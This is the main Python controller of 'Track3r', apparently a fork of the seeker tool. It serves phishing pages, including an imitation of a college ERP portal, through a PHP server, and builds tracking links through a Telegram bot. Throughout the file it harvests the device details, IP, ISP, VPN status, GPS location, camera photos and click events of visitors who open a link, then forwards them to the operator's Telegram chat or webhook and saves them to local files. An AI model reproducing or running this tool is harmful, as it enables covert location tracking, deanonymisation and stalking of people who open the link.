#!/usr/bin/env python3

VERSION = '2.0.0'

R = '\033[31m'  # red
G = '\033[32m'  # green
C = '\033[36m'  # cyan
W = '\033[0m'  # white
Y = '\033[33m'  # yellow

import sys
import atexit
import threading
import utils
import argparse
import requests
import traceback
import shutil
from datetime import datetime, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from time import sleep
from os import path, kill, mkdir, getenv, environ, remove, devnull, listdir
from json import loads, dumps, decoder
from packaging import version

parser = argparse.ArgumentParser()
parser.add_argument('-k', '--kml', help='KML filename')
parser.add_argument(
    '-p', '--port', type=int, default=10000, help='Web server port [ Default : 10000 ]'
)
parser.add_argument('-u', '--update', action='store_true', help='Check for updates')
parser.add_argument('-v', '--version', action='store_true', help='Prints version')
parser.add_argument(
    '-t',
    '--template',
    type=int,
    help='Load template and loads parameters from env variables',
)
parser.add_argument(
    '-d',
    '--debugHTTP',
    type=bool,
    default=False,
    help='Disable HTTPS redirection for testing only',
)
parser.add_argument(
    '-tg', '--telegram', help='Telegram bot API token [ Format -> token:chatId ]'
)
parser.add_argument(
    '-wh', '--webhook', help='Webhook URL [ POST method & unauthenticated ]'
)

args = parser.parse_args()
kml_fname = args.kml
port = int(getenv('PORT') or args.port)
chk_upd = args.update
print_v = args.version
_tg_token = getenv('TELEGRAM_BOT_TOKEN') or getenv('BOT_TOKEN')
_tg_chat_id = getenv('TELEGRAM_CHAT_ID') or getenv('CHAT_ID')
telegram = (
    f'{_tg_token}:{_tg_chat_id}'
    if _tg_token and _tg_chat_id
    else (getenv('TELEGRAM') or args.telegram)
)
webhook = getenv('WEBHOOK') or args.webhook

if (
    getenv('DEBUG_HTTP')
    and (getenv('DEBUG_HTTP') == '1' or getenv('DEBUG_HTTP').lower() == 'true')
) or args.debugHTTP is True:
    environ['DEBUG_HTTP'] = '1'
else:
    environ['DEBUG_HTTP'] = '0'

templateNum = (
    int(getenv('TEMPLATE'))
    if getenv('TEMPLATE') and getenv('TEMPLATE').isnumeric()
    else args.template
)

path_to_script = path.dirname(path.realpath(__file__))

SITE = ''
SERVER_PROC = None
TG_BOT = None
ACTIVE_TEMPLATE_NAME = ''
ACTIVE_TEMPLATE_IDX = 0
LOG_DIR = f'{path_to_script}/logs'
DB_DIR = f'{path_to_script}/db'
LOG_FILE = f'{LOG_DIR}/php.log'
LINKS_FILE = f'{LOG_DIR}/created_urls.json'
DATA_FILE = f'{DB_DIR}/results.csv'
JSON_DATA_FILE = f'{DB_DIR}/results.json'
INFO = f'{LOG_DIR}/info.txt'
RESULT = f'{LOG_DIR}/result.txt'
PHOTO = f'{LOG_DIR}/photo.txt'
PHOTO_QUEUE = f'{LOG_DIR}/photo_queue'
EVENT_QUEUE = f'{LOG_DIR}/event_queue'
TEMPLATES_JSON = f'{path_to_script}/template/templates.json'
TEMP_KML = f'{path_to_script}/template/sample.kml'
META_FILE = f'{path_to_script}/metadata.json'
META_URL = 'https://raw.githubusercontent.com/thewhiteh4t/seeker/master/metadata.json'
PID_FILE = f'{path_to_script}/pid'

if not path.isdir(LOG_DIR):
    mkdir(LOG_DIR)

if not path.isdir(DB_DIR):
    mkdir(DB_DIR)


def chk_update():
    try:
        print('> Fetching Metadata...', end='')
        rqst = requests.get(META_URL, timeout=5)
        meta_sc = rqst.status_code
        if meta_sc == 200:
            print('OK')
            metadata = rqst.text
            json_data = loads(metadata)
            gh_version = json_data['version']
            if version.parse(gh_version) > version.parse(VERSION):
                print(f'> New Update Available : {gh_version}')
            else:
                print('> Already up to date.')
    except Exception as exc:
        utils.print(f'Exception : {str(exc)}')


if chk_upd is True:
    chk_update()
    sys.exit()

if print_v is True:
    utils.print(VERSION)
    sys.exit()

import socket
import importlib
from csv import writer
import subprocess as subp
from ipaddress import ip_address
from signal import SIGTERM, signal

# temporary workaround for psutil exception on termux
with open(devnull, 'w') as nf:
    sys.stderr = nf
    import psutil
sys.stderr = sys.__stderr__


def banner():
    art = r"""
  ______                __   _____
 /_  __/________ ______/ /__|__  /_____
  / / / ___/ __ `/ ___/ //_/ /_ </ ___/
 / / / /  / /_/ / /__/ ,<  ___/ / /
/_/ /_/   \__,_/\___/_/|_|/____/_/
"""
    utils.print(f'{G}{art}{W}\n')
    utils.print(f'{G}[>] {C}Created By   : {W}SyAM')
    utils.print(f'{G}[>] {C}Version      : {W}{VERSION}\n')


def send_webhook(content, msg_type):
    if webhook is not None:
        if not webhook.lower().startswith('http://') and not webhook.lower().startswith(
            'https://'
        ):
            utils.print(f'{R}[-] {C}Protocol missing, include http:// or https://{W}')
            return
        if webhook.lower().startswith('https://discord.com/api/webhooks'):
            from discord_webhook import discord_sender

            discord_sender(webhook, msg_type, content)
        else:
            requests.post(webhook, json=content)


def send_telegram(content, msg_type):
    if telegram is not None:
        tmpsplit = telegram.split(':')
        if len(tmpsplit) < 3:
            utils.print(
                f'{R}[-] {C}Telegram API token invalid! Format -> token:chatId{W}'
            )
            return
        from telegram_api import tgram_sender

        tgram_sender(msg_type, content, tmpsplit)


def init_tg_bot():
    global TG_BOT
    if TG_BOT is None and telegram is not None:
        try:
            from telegram_api import TelegramBotController

            TG_BOT = TelegramBotController(telegram)
            utils.QUIET = True
        except Exception as exc:
            utils.print(f'{R}[-] {C}Telegram Bot Init Error : {W}{exc}', force=True)
            TG_BOT = None
    return TG_BOT


def start_placeholder_server(bind_port):
    class _HealthHandler(BaseHTTPRequestHandler):
        def do_GET(self):
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.end_headers()
            self.wfile.write(b'Track3r is running.')

        def log_message(self, format, *args):
            pass

    srv = ThreadingHTTPServer(('0.0.0.0', bind_port), _HealthHandler)
    t = threading.Thread(target=srv.serve_forever, daemon=True)
    t.start()
    return srv


def get_service_url():
    ext = getenv('RENDER_EXTERNAL_URL')
    if ext:
        return ext.rstrip('/')
    return f'http://0.0.0.0:{port}'


def build_template_url(tpl_idx):
    from telegram_api import generate_short_id

    base = get_service_url()
    full_id = f'{tpl_idx}{generate_short_id()}'
    return f'{base}/?id={full_id}', full_id


def _load_created_urls():
    if path.isfile(LINKS_FILE):
        try:
            with open(LINKS_FILE, 'r') as lf:
                data = loads(lf.read())
                if isinstance(data, list):
                    return data
        except Exception:
            pass
    return []


def _record_created_url(entry):
    entries = _load_created_urls()
    entries.append(entry)
    with open(LINKS_FILE, 'w') as lf:
        lf.write(dumps(entries, indent=2))


def notify_tg_ready():
    if TG_BOT is not None:
        link_url, short_id = build_template_url(ACTIVE_TEMPLATE_IDX)
        created_at = datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M:%S UTC')
        _record_created_url(
            {
                'id': short_id,
                'template': ACTIVE_TEMPLATE_NAME,
                'dir_name': SITE,
                'url': link_url,
                'created_at': created_at,
            }
        )
        msg_id = TG_BOT.send(
            f'✅ <b>Link Ready</b>\n\n'
            f'<b>Template:</b> {ACTIVE_TEMPLATE_NAME}\n'
            f'<b>ID:</b> <code>{short_id}</code>\n'
            f'<b>Created:</b> {created_at}\n'
            f'<b>URL:</b> {link_url}',
            reply_markup=TG_BOT.link_ready_markup(short_id),
        )
        if msg_id:
            TG_BOT.menu_msg_id = msg_id


def _sub_menu_markup():
    return {'inline_keyboard': [[{'text': '⬅️ Back to Menu', 'callback_data': 'menu:main'}]]}


def _send_tg_links(msg_id=None):
    entries = _load_created_urls()
    if not entries:
        TG_BOT.edit_or_send('🔗 No URLs created yet.', reply_markup=_sub_menu_markup(), msg_id=msg_id)
        return
    lines = [f'🔗 <b>Created URLs ({len(entries)} total)</b>\n']
    for i, item in enumerate(entries[-15:], start=max(1, len(entries) - 14)):
        lines.append(
            f'{i}. <b>{item.get("template")}</b> (<code>{item.get("id")}</code>)\n'
            f'   {item.get("url")}\n'
            f'   <i>{item.get("created_at")}</i>'
        )
    TG_BOT.edit_or_send('\n'.join(lines), reply_markup=_sub_menu_markup(), msg_id=msg_id)


def _send_tg_status(msg_id=None):
    running = SERVER_PROC is not None and SERVER_PROC.poll() is None
    grp_connected = TG_BOT.logs_chat_id != TG_BOT.chat_id
    grp_status = (
        f'✅ Connected (<code>{TG_BOT.logs_chat_id}</code>)'
        if grp_connected
        else '⏳ Send /link in Track3r group to connect'
    )
    links_count = len(_load_created_urls())
    TG_BOT.edit_or_send(
        f'📊 <b>Track3r Status</b>\n\n'
        f'<b>Server:</b> {"🟢 Online" if running else "🔴 Offline"}\n'
        f'<b>Created Links:</b> {links_count}\n'
        f'<b>Logs Group:</b> {grp_status}\n'
        f'<b>Base URL:</b> {get_service_url()}',
        reply_markup=_sub_menu_markup(),
        msg_id=msg_id,
    )


def _send_tg_logs(msg_id=None):
    if path.isfile(JSON_DATA_FILE):
        try:
            with open(JSON_DATA_FILE, 'r') as jf:
                entries = loads(jf.read())
            if entries:
                latest = entries[-1]
                dev = latest.get('device_info') or {}
                loc = latest.get('location') or {}
                TG_BOT.edit_or_send(
                    f'📁 <b>Captured Logs ({len(entries)} total)</b>\n\n'
                    f'<b>Latest Time:</b> {latest.get("timestamp")}\n'
                    f'<b>Link ID:</b> <code>{dev.get("link_id") or "N/A"}</code>\n'
                    f'<b>IP:</b> {dev.get("ip")}\n'
                    f'<b>Location:</b> {loc.get("lat")}, {loc.get("lon")}',
                    reply_markup=_sub_menu_markup(),
                    msg_id=msg_id,
                )
                return
        except Exception as exc:
            TG_BOT.edit_or_send(f'Error reading logs: {exc}', reply_markup=_sub_menu_markup(), msg_id=msg_id)
            return
    TG_BOT.edit_or_send('📁 No logs captured yet.', reply_markup=_sub_menu_markup(), msg_id=msg_id)


def handle_tg_commands():
    global SITE
    if TG_BOT is None:
        return
    for kind, val, ev_msg_id in TG_BOT.poll_once(timeout=0):
        action = val.lower() if kind == 'text' else val
        if action in ('/start', '/menu'):
            TG_BOT.send_welcome(force_new=True)
        elif action == 'menu:main':
            TG_BOT.send_welcome(msg_id=ev_msg_id)
        elif action in ('/status', 'menu:status'):
            _send_tg_status(msg_id=ev_msg_id if kind == 'callback' else None)
        elif action in ('/links', 'menu:links'):
            _send_tg_links(msg_id=ev_msg_id if kind == 'callback' else None)
        elif action in ('/logs', 'menu:logs'):
            _send_tg_logs(msg_id=ev_msg_id if kind == 'callback' else None)
        elif action in ('/shorten', 'menu:shorten'):
            TG_BOT.shorten_url_interactive(msg_id=ev_msg_id if kind == 'callback' else None)
        elif kind == 'callback' and action.startswith('short:'):
            sid_target = action.split(':', 1)[1]
            entries = _load_created_urls()
            match_url = next((e.get('url') for e in reversed(entries) if e.get('id') == sid_target), None)
            if match_url:
                TG_BOT.shorten_url_interactive(prefill_url=match_url, msg_id=ev_msg_id)
            else:
                TG_BOT.shorten_url_interactive(msg_id=ev_msg_id)
        elif action in ('/template', 'menu:create'):
            new_site = template_select(
                SITE,
                force_interactive=True,
                allow_cancel=True,
                msg_id=ev_msg_id if kind == 'callback' else None,
            )
            if new_site:
                SITE = new_site
                notify_tg_ready()


def template_select(site, force_interactive=False, allow_cancel=False, msg_id=None):
    global ACTIVE_TEMPLATE_NAME, ACTIVE_TEMPLATE_IDX
    utils.print(f'{Y}[!] Select a Template :{W}\n')

    with open(TEMPLATES_JSON, 'r') as templ:
        templ_info = templ.read()

    templ_json = loads(templ_info)

    for item in templ_json['templates']:
        name = item['name']
        utils.print(f'{G}[{templ_json["templates"].index(item)}] {C}{name}{W}')

    try:
        selected = -1
        if not force_interactive and templateNum is not None:
            if templateNum >= 0 and templateNum < len(templ_json['templates']):
                selected = templateNum
        elif TG_BOT is not None:
            utils.print(f'{G}[+] {C}Waiting for template selection via Telegram...{W}')
            selected = TG_BOT.select_template_interactive(
                templ_json['templates'], allow_cancel=allow_cancel, msg_id=msg_id
            )
            if selected is None:
                return None
            if isinstance(selected, dict):
                site = selected['dir_name']
                ACTIVE_TEMPLATE_NAME = selected['name']
                ACTIVE_TEMPLATE_IDX = selected['key']
                with open(f'{LOG_DIR}/active_template.txt', 'w') as active_f:
                    active_f.write(site)
                return site
        else:
            selected = int(input(f'{G}[>] {W}'))
        if selected < 0:
            print()
            utils.print(f'{R}[-] {C}Invalid Input!{W}')
            sys.exit()
    except ValueError:
        print()
        utils.print(f'{R}[-] {C}Invalid Input!{W}')
        sys.exit()

    try:
        site = templ_json['templates'][selected]['dir_name']
        ACTIVE_TEMPLATE_NAME = templ_json['templates'][selected]['name']
        ACTIVE_TEMPLATE_IDX = selected
    except IndexError:
        print()
        utils.print(f'{R}[-] {C}Invalid Input!{W}')
        sys.exit()

    print()
    utils.print(
        f'{G}[+] {C}Loading {Y}{templ_json["templates"][selected]["name"]} {C}Template...{W}'
    )

    imp_file = templ_json['templates'][selected]['import_file']
    mod_name = f'template.{imp_file}'
    if mod_name in sys.modules:
        importlib.reload(sys.modules[mod_name])
    else:
        importlib.import_module(mod_name)

    with open(f'{LOG_DIR}/active_template.txt', 'w') as active_f:
        active_f.write(site)
    shutil.copyfile(
        'php/error.php',
        f'template/{templ_json["templates"][selected]["dir_name"]}/error_handler.php',
    )
    shutil.copyfile(
        'php/info.php',
        f'template/{templ_json["templates"][selected]["dir_name"]}/info_handler.php',
    )
    shutil.copyfile(
        'php/result.php',
        f'template/{templ_json["templates"][selected]["dir_name"]}/result_handler.php',
    )
    jsdir = f'template/{templ_json["templates"][selected]["dir_name"]}/js'
    if not path.isdir(jsdir):
        mkdir(jsdir)
    shutil.copyfile('js/location.js', jsdir + '/location.js')
    if path.isfile('js/inapp-notice.js'):
        shutil.copyfile('js/inapp-notice.js', jsdir + '/inapp-notice.js')
    return site


def server():
    print()
    port_free = False
    utils.print(f'{G}[+] {C}Port : {W}{port}\n')
    utils.print(f'{G}[+] {C}Starting PHP Server...{W}', end='')
    cmd = ['php', '-S', f'0.0.0.0:{port}', 'router.php']

    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        try:
            sock.connect(('127.0.0.1', port))
        except ConnectionRefusedError:
            port_free = True

    if not port_free and path.exists(PID_FILE):
        with open(PID_FILE, 'r') as pid_info:
            pid = int(pid_info.read().strip())
            try:
                old_proc = psutil.Process(pid)
                utils.print(f'{C}[ {R}✘{C} ]{W}')
                utils.print(
                    f'{Y}[!] Old instance of php server found, restarting...{W}'
                )
                utils.print(f'{G}[+] {C}Starting PHP Server...{W}', end='')
                try:
                    sleep(1)
                    if old_proc.status() != 'running':
                        old_proc.kill()
                    else:
                        utils.print(f'{C}[ {R}✘{C} ]{W}')
                        utils.print(
                            f'{R}[-] {C}Unable to kill php server process, kill manually{W}'
                        )
                        sys.exit()
                except psutil.NoSuchProcess:
                    pass
            except psutil.NoSuchProcess:
                utils.print(f'{C}[ {R}✘{C} ]{W}')
                utils.print(
                    f'{R}[-] {C}Port {W}{port} {C}is being used by some other service.{W}'
                )
                sys.exit()
    elif not port_free and not path.exists(PID_FILE):
        utils.print(f'{C}[ {R}✘{C} ]{W}')
        utils.print(
            f'{R}[-] {C}Port {W}{port} {C}is being used by some other service.{W}'
        )
        sys.exit()
    elif port_free:
        pass

    global SERVER_PROC
    with open(LOG_FILE, 'w') as phplog:
        proc = subp.Popen(cmd, stdout=phplog, stderr=phplog)
        SERVER_PROC = proc
        with open(PID_FILE, 'w') as pid_out:
            pid_out.write(str(proc.pid))

        sleep(3)

        try:
            php_rqst = requests.get(f'http://127.0.0.1:{port}/index.html')
            php_sc = php_rqst.status_code
            if php_sc == 200:
                utils.print(f'{C}[ {G}✔{C} ]{W}')
                print()
            else:
                utils.print(f'{C}[ {R}Status : {php_sc}{C} ]{W}')
                cl_quit()
        except requests.ConnectionError:
            utils.print(f'{C}[ {R}✘{C} ]{W}')
            cl_quit()


def wait():
    printed = False
    while True:
        sleep(0.5)
        handle_tg_commands()
        info_size = path.getsize(INFO) if path.isfile(INFO) else 0
        res_size = path.getsize(RESULT) if path.isfile(RESULT) else 0
        photo_size = path.getsize(PHOTO) if path.isfile(PHOTO) else 0
        queued_photos = (
            sorted(f for f in listdir(PHOTO_QUEUE) if f.endswith('.json'))
            if path.isdir(PHOTO_QUEUE)
            else []
        )
        queued_events = (
            sorted(f for f in listdir(EVENT_QUEUE) if f.endswith('.json'))
            if path.isdir(EVENT_QUEUE)
            else []
        )
        if info_size == 0 and res_size == 0 and photo_size == 0 and not queued_photos and not queued_events and printed is False:
            utils.print(f'{G}[+] {C}Waiting for Client...{Y}[ctrl+c to exit]{W}\n')
            printed = True
        if info_size > 0:
            parse_info()
            printed = False
        if res_size > 0:
            parse_result()
            printed = False
        if photo_size > 0 or queued_photos:
            parse_photo_notice()
            printed = False
        if queued_events:
            parse_events()
            printed = False


def lookup_ip_info(ip_str):
    """Query IP/ISP geolocation and VPN/Proxy status with fallback providers."""
    try:
        r = requests.get(
            f'http://ip-api.com/json/{ip_str}?fields=status,continent,country,regionName,city,isp,org,as,timezone,proxy,hosting,mobile',
            timeout=8,
        )
        if r.status_code == 200:
            d = loads(r.text)
            if d.get('status') == 'success':
                is_proxy = bool(d.get('proxy'))
                is_hosting = bool(d.get('hosting'))
                if is_proxy and is_hosting:
                    vpn_status = 'Detected (Proxy/VPN & Datacenter)'
                elif is_proxy:
                    vpn_status = 'Detected (VPN/Proxy)'
                elif is_hosting:
                    vpn_status = 'Detected (Datacenter/VPN)'
                else:
                    vpn_status = 'Not Detected'
                return {
                    'continent': d.get('continent'),
                    'country': d.get('country'),
                    'region': d.get('regionName'),
                    'city': d.get('city'),
                    'org': d.get('org'),
                    'isp': d.get('isp'),
                    'asn': d.get('as'),
                    'timezone': d.get('timezone'),
                    'vpn_proxy': vpn_status,
                    'mobile': bool(d.get('mobile')),
                }
    except Exception:
        pass

    try:
        r = requests.get(f'https://ipwho.is/{ip_str}', timeout=8)
        if r.status_code == 200:
            d = loads(r.text)
            if d.get('success', True) is not False:
                conn = d.get('connection') or {}
                tz = d.get('timezone') or {}
                sec = d.get('security') or {}
                is_sec_vpn = any(
                    bool(sec.get(k)) for k in ('vpn', 'proxy', 'tor', 'hosting')
                )
                return {
                    'continent': d.get('continent'),
                    'country': d.get('country'),
                    'region': d.get('region'),
                    'city': d.get('city'),
                    'org': conn.get('org') or d.get('org'),
                    'isp': conn.get('isp') or d.get('isp'),
                    'asn': conn.get('asn'),
                    'timezone': tz.get('id') if isinstance(tz, dict) else tz,
                    'vpn_proxy': 'Detected (VPN/Proxy)' if is_sec_vpn else 'Not Detected',
                    'mobile': False,
                }
    except Exception:
        pass

    try:
        r = requests.get(f'https://ipwhois.app/json/{ip_str}', timeout=8)
        if r.status_code == 200:
            d = loads(r.text)
            if d.get('success', True) is not False:
                return {
                    'continent': d.get('continent'),
                    'country': d.get('country'),
                    'region': d.get('region'),
                    'city': d.get('city'),
                    'org': d.get('org'),
                    'isp': d.get('isp'),
                    'asn': d.get('asn'),
                    'timezone': d.get('timezone'),
                    'vpn_proxy': 'Unavailable',
                    'mobile': False,
                }
    except Exception:
        pass
    return None


def parse_info():
    """Process device and IP info immediately on page visit (no permission needed)."""
    timestamp = datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M:%S UTC')
    with open(INFO, 'r') as info_file:
        info_content = info_file.read()
    with open(INFO, 'w+'):
        pass
    if not info_content or info_content.strip() == '':
        return
    try:
        info_json = loads(info_content)
    except decoder.JSONDecodeError:
        utils.print(f'{R}[-] {C}Exception : {R}{traceback.format_exc()}{W}')
        return

    info_json['timestamp'] = timestamp
    session_id = info_json.get('session_id')
    record = {
        'session_id': session_id,
        'timestamp': timestamp,
        'device_info': info_json,
        'ip_info': None,
        'location': None,
    }

    var_os = info_json.get('os', 'Not Available')
    var_platform = info_json.get('platform', 'Not Available')
    var_cores = info_json.get('cores', 'Not Available')
    var_ram = info_json.get('ram', 'Not Available')
    var_vendor = info_json.get('vendor', 'Not Available')
    var_render = info_json.get('render', 'Not Available')
    var_res = str(info_json.get('wd', 'N/A')) + 'x' + str(info_json.get('ht', 'N/A'))
    var_browser = info_json.get('browser', 'Not Available')
    var_ip = info_json.get('ip', 'Unknown')
    var_ipv4 = info_json.get('ipv4') or 'Unavailable'
    var_ipv6 = info_json.get('ipv6') or 'Unavailable'
    var_port = info_json.get('source_port') or 'Unavailable'

    device_info = f"""{Y}[!] Device Information ({timestamp}) :{W}

{G}[+] {C}Device     : {W}{info_json.get('device_brand', 'Unknown')}
{G}[+] {C}Visitor    : {W}{info_json.get('visitor_status', 'First-Time Visitor')} (Visits: {info_json.get('visit_count', 1)})
{G}[+] {C}OS         : {W}{var_os}
{G}[+] {C}Platform   : {W}{var_platform}
{G}[+] {C}CPU Cores  : {W}{var_cores}
{G}[+] {C}RAM        : {W}{var_ram}
{G}[+] {C}GPU Vendor : {W}{var_vendor}
{G}[+] {C}GPU        : {W}{var_render}
{G}[+] {C}Resolution : {W}{var_res}
{G}[+] {C}Browser    : {W}{var_browser}
{G}[+] {C}Source IP  : {W}{var_ip} ({info_json.get('ip_version', 'N/A')})
{G}[+] {C}IPv4       : {W}{var_ipv4}
{G}[+] {C}IPv6       : {W}{var_ipv6}
{G}[+] {C}SourcePort : {W}{var_port}
"""
    utils.print(device_info)
    send_telegram(info_json, 'device_info')
    send_webhook(info_json, 'device_info')

    try:
        is_priv = ip_address(var_ip).is_private
    except ValueError:
        is_priv = True

    if is_priv:
        utils.print(f'{Y}[!] Skipping IP recon because IP address is private{W}')
    else:
        data = lookup_ip_info(var_ip)
        if data:
            data['session_id'] = session_id
            record['ip_info'] = data
            ip_info = f"""{Y}[!] IP Information :{W}

{G}[+] {C}Continent : {W}{data.get('continent')}
{G}[+] {C}Country   : {W}{data.get('country')}
{G}[+] {C}Region    : {W}{data.get('region')}
{G}[+] {C}City      : {W}{data.get('city')}
{G}[+] {C}Org       : {W}{data.get('org')}
{G}[+] {C}ISP       : {W}{data.get('isp')}
{G}[+] {C}VPN/Proxy : {W}{data.get('vpn_proxy')}
"""
            utils.print(ip_info)
            send_telegram(data, 'ip_info')
            send_webhook(data, 'ip_info')

    jsonout(record)


def parse_result():
    """Process geolocation result once user allows or denies permission."""
    with open(RESULT, 'r') as result_file:
        results = result_file.read()
    with open(RESULT, 'w+'):
        pass
    if not results or results.strip() == '':
        return
    try:
        result_json = loads(results)
    except decoder.JSONDecodeError:
        utils.print(f'{R}[-] {C}Exception : {R}{traceback.format_exc()}{W}')
        return

    session_id = result_json.get('session_id')
    status = result_json.get('status')
    if status == 'success':
        var_lat = result_json['lat']
        var_lon = result_json['lon']
        var_acc = result_json['acc']
        var_alt = result_json['alt']
        var_dir = result_json['dir']
        var_spd = result_json['spd']

        loc_info = f"""{Y}[!] Location Information :{W}

{G}[+] {C}Latitude  : {W}{var_lat}
{G}[+] {C}Longitude : {W}{var_lon}
{G}[+] {C}Accuracy  : {W}{var_acc}
{G}[+] {C}Altitude  : {W}{var_alt}
{G}[+] {C}Direction : {W}{var_dir}
{G}[+] {C}Speed     : {W}{var_spd}
"""
        maps_link = f'https://www.google.com/maps/place/{var_lat.strip(" deg")}+{var_lon.strip(" deg")}'
        result_json['url'] = maps_link
        utils.print(loc_info)
        send_telegram(result_json, 'location')
        send_webhook(result_json, 'location')
        gmaps_url = f'{G}[+] {C}Google Maps : {W}{maps_link}'
        gmaps_json = {
            'session_id': session_id,
            'url': maps_link,
        }
        utils.print(gmaps_url)
        send_webhook(gmaps_json, 'url')

        if kml_fname is not None:
            kmlout(var_lat, var_lon)
        csvout([session_id or '', var_lat, var_lon, var_acc, var_alt, var_dir, var_spd])
    else:
        var_err = result_json.get('error', 'Unknown error')
        utils.print(f'{R}[-] {C}{var_err}\n')
        send_telegram(result_json, 'error')
        send_webhook(result_json, 'error')

    jsonout(
        {
            'session_id': session_id,
            'timestamp': datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M:%S UTC'),
            'location': result_json,
        }
    )


def parse_photo_notice():
    """Process queued camera photos/notices."""
    if path.isdir(PHOTO_QUEUE):
        for fname in sorted(f for f in listdir(PHOTO_QUEUE) if f.endswith('.json')):
            fpath = path.join(PHOTO_QUEUE, fname)
            try:
                with open(fpath, 'r') as pf:
                    content = pf.read()
                remove(fpath)
                if content and content.strip():
                    photo_json = loads(content)
                    send_telegram(photo_json, 'photo_notice')
                    img_path = photo_json.get('path')
                    if img_path and path.isfile(img_path):
                        try:
                            remove(img_path)
                        except OSError:
                            pass
            except Exception:
                pass
    if path.isfile(PHOTO):
        with open(PHOTO, 'r') as pf:
            content = pf.read()
        with open(PHOTO, 'w+'):
            pass
        if content and content.strip():
            try:
                photo_json = loads(content)
                send_telegram(photo_json, 'photo_notice')
            except decoder.JSONDecodeError:
                pass


def parse_events():
    """Process queued page click events."""
    if not path.isdir(EVENT_QUEUE):
        return
    for fname in sorted(f for f in listdir(EVENT_QUEUE) if f.endswith('.json')):
        fpath = path.join(EVENT_QUEUE, fname)
        try:
            with open(fpath, 'r') as ef:
                content = ef.read()
            remove(fpath)
            if content and content.strip():
                ev_json = loads(content)
                send_telegram(ev_json, 'page_event')
        except Exception:
            pass


def data_parser():
    parse_info()
    parse_result()


def kmlout(var_lat, var_lon):
    with open(TEMP_KML, 'r') as kml_sample:
        kml_sample_data = kml_sample.read()

    kml_sample_data = kml_sample_data.replace('LONGITUDE', var_lon.strip(' deg'))
    kml_sample_data = kml_sample_data.replace('LATITUDE', var_lat.strip(' deg'))

    with open(f'{path_to_script}/{kml_fname}.kml', 'w') as kml_gen:
        kml_gen.write(kml_sample_data)

    utils.print(f'{Y}[!] KML File Generated!{W}')
    utils.print(f'{G}[+] {C}Path : {W}{path_to_script}/{kml_fname}.kml')


def csvout(row):
    with open(DATA_FILE, 'a') as csvfile:
        csvwriter = writer(csvfile)
        csvwriter.writerow(row)
    utils.print(f'{G}[+] {C}Data Saved : {W}{path_to_script}/db/results.csv\n')


def jsonout(record):
    existing = []
    if path.isfile(JSON_DATA_FILE):
        try:
            with open(JSON_DATA_FILE, 'r') as jf:
                loaded = loads(jf.read())
                if isinstance(loaded, list):
                    existing = loaded
        except Exception:
            existing = []
    existing.append(record)
    with open(JSON_DATA_FILE, 'w') as jf:
        jf.write(dumps(existing, indent=2))
    utils.print(f'{G}[+] {C}JSON Saved : {W}{JSON_DATA_FILE}\n')


def clear():
    with open(RESULT, 'w+'):
        pass
    with open(INFO, 'w+'):
        pass
    with open(PHOTO, 'w+'):
        pass


def repeat():
    clear()
    wait()


STOP_EVENT = threading.Event()
PING_INTERVAL = int(getenv('PING_INTERVAL') or 600)


def start_keep_alive():
    """Periodically ping the external Render URL /health endpoint to keep the service awake."""
    ext_url = getenv('KEEP_ALIVE_URL') or getenv('RENDER_EXTERNAL_URL')
    target_url = (
        f"{ext_url.rstrip('/')}/health"
        if ext_url
        else f'http://127.0.0.1:{port}/health'
    )

    def _ping_loop():
        while not STOP_EVENT.wait(PING_INTERVAL):
            try:
                requests.get(target_url, timeout=10)
            except Exception:
                pass

    t = threading.Thread(target=_ping_loop, daemon=True)
    t.start()


def cleanup_php():
    STOP_EVENT.set()
    global SERVER_PROC
    if SERVER_PROC is not None:
        try:
            if SERVER_PROC.poll() is None:
                SERVER_PROC.terminate()
                SERVER_PROC.wait(timeout=3)
        except Exception:
            try:
                SERVER_PROC.kill()
            except Exception:
                pass
        SERVER_PROC = None
    if path.isfile(PID_FILE):
        try:
            with open(PID_FILE, 'r') as pid_info:
                pid = int(pid_info.read().strip())
                kill(pid, SIGTERM)
        except Exception:
            pass
        try:
            remove(PID_FILE)
        except OSError:
            pass


def handle_sigterm(signum, frame):
    utils.print(f'\n{R}[-] {C}Received SIGTERM, shutting down PHP server...{W}')
    cleanup_php()
    sys.exit(0)


atexit.register(cleanup_php)
signal(SIGTERM, handle_sigterm)


def cl_quit():
    cleanup_php()
    sys.exit()


try:
    banner()
    clear()
    init_tg_bot()
    if TG_BOT is not None and templateNum is None:
        SITE = 'erp'
        ACTIVE_TEMPLATE_NAME = 'TGPCET ERP Portal'
        ACTIVE_TEMPLATE_IDX = 8
        with open(f'{LOG_DIR}/active_template.txt', 'w') as active_f:
            active_f.write(SITE)
        server()
        start_keep_alive()
        TG_BOT.send_welcome(force_new=True)
    else:
        SITE = template_select(SITE)
        server()
        start_keep_alive()
        notify_tg_ready()
    wait()
    data_parser()
except KeyboardInterrupt:
    utils.print(f'{R}[-] {C}Keyboard Interrupt.{W}')
    cl_quit()
else:
    repeat()
